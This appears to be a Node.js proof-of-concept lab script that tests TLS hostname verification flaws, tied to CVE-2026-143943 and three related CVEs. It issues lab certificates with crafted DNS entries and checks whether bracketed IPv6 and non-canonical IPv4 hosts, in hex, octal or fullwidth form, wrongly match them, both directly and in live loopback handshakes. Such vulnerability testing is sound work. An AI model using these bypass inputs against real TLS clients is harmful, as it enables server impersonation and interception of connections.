// Lab 1: CVE-2026-143943 (+ Oct 2026 lineage CVE-2026-106072, CVE-2026-105483, CVE-2026-106069)
// Proves bracketed IPv6 literal ('[::1]' from new URL('https://[::1]').hostname)
// skips IP SAN matching and matches DNS:[::1] on Node.js < 24.24.0, while rejecting IP:::1.
import tls from 'node:tls';
import crypto from 'node:crypto';
import net from 'node:net';
import { createCert } from './_x509.mjs';

function x509ToPeerCert(pem) {
  const x = new crypto.X509Certificate(pem);
  const cnMatch = x.subject.match(/CN=(.+)/);
  return {
    subject: cnMatch ? { CN: cnMatch[1] } : {},
    subjectaltname: x.subjectAltName || undefined,
  };
}

function check(label, host, peerCert) {
  const err = tls.checkServerIdentity(host, peerCert);
  const status = err ? `REJECT (${err.code}: ${err.reason})` : 'ACCEPT';
  console.log(`  [${label}] host=${JSON.stringify(host)} => ${status}`);
  return !err;
}

async function runLiveHandshakeTest(label, ca, serverCert, connectHost, servername) {
  return new Promise((resolve) => {
    const server = tls.createServer({ key: serverCert.key, cert: serverCert.cert }, (s) => {
      s.end('ok');
    });
    server.listen(0, '127.0.0.1', () => {
      const { port } = server.address();
      const client = tls.connect({
        host: connectHost,
        port,
        ca: ca.cert,
        servername,
        rejectUnauthorized: true,
      }, () => {
        const res = { ok: true, authorized: client.authorized, err: null };
        client.end();
        server.close(() => resolve(res));
      });
      client.on('error', (err) => {
        const res = { ok: false, authorized: false, err: `${err.code}: ${err.reason || err.message}` };
        server.close(() => resolve(res));
      });
    });
  });
}

console.log(`Node.js ${process.version}`);

const ca = createCert({ cn: 'Lab-Root-CA', isCA: true });
const certDnsBracket = createCert({ cn: 'evil-ipv6', issuer: ca, dnsNames: ['[::1]'] });
const certIpV6 = createCert({ cn: 'legit-ipv6', issuer: ca, ipAddresses: ['::1'] });
const certDnsIpV4 = createCert({ cn: 'evil-ipv4', issuer: ca, dnsNames: ['127.0.0.1'] });
const certIpV4OctalTarget = createCert({ cn: 'octal-target', issuer: ca, ipAddresses: ['87.0.0.1'] });
const certSlashTarget = createCert({ cn: 'agent1', issuer: ca, dnsNames: ['agent1'] });

const urlHost = new URL('https://[::1]/').hostname;
console.log(`new URL('https://[::1]/').hostname === ${JSON.stringify(urlHost)}, net.isIP(urlHost) === ${net.isIP(urlHost)}`);

console.log('\n--- Part A: Direct tls.checkServerIdentity() ---');
console.log('1) CVE-2026-143943 (bracketed IPv6 literal):');
check('DNS:[::1] cert (attacker)', urlHost, x509ToPeerCert(certDnsBracket.cert));
check('IP:::1 cert (legitimate)', urlHost, x509ToPeerCert(certIpV6.cert));
check('IP:::1 cert (unbracketed)', '::1', x509ToPeerCert(certIpV6.cert));

console.log('2) Oct 2026 lineage (non-canonical IPv4 / fullwidth / octal):');
check('CVE-2026-106072 0x7f.0.0.1 vs DNS:127.0.0.1', '0x7f.0.0.1', x509ToPeerCert(certDnsIpV4.cert));
check('CVE-2026-106072 127.1 vs DNS:127.0.0.1', '127.1', x509ToPeerCert(certDnsIpV4.cert));
check('CVE-2026-105483 fullwidth １２７.0.0.1 vs DNS:127.0.0.1', '１２７.0.0.1', x509ToPeerCert(certDnsIpV4.cert));
check('CVE-2026-106069 octal 0127.0.0.1 vs IP:87.0.0.1', '0127.0.0.1', x509ToPeerCert(certIpV4OctalTarget.cert));

console.log('3) v24.24.0 forbiddenHostCodePoint hardening:');
check('agent1/.bank.example vs DNS:agent1', 'agent1/.bank.example', x509ToPeerCert(certSlashTarget.cert));

console.log('\n--- Part B: Live TLS handshake with servername = new URL("https://[::1]").hostname ---');
const rEvil = await runLiveHandshakeTest('DNS:[::1]', ca, certDnsBracket, '127.0.0.1', urlHost);
console.log(`  Live handshake with DNS:[::1] cert:   ${rEvil.ok ? 'CONNECTED (authorized=' + rEvil.authorized + ')' : 'REJECTED (' + rEvil.err + ')'}`);
const rLegit = await runLiveHandshakeTest('IP:::1', ca, certIpV6, '127.0.0.1', urlHost);
console.log(`  Live handshake with IP:::1 cert:      ${rLegit.ok ? 'CONNECTED (authorized=' + rLegit.authorized + ')' : 'REJECTED (' + rLegit.err + ')'}`);
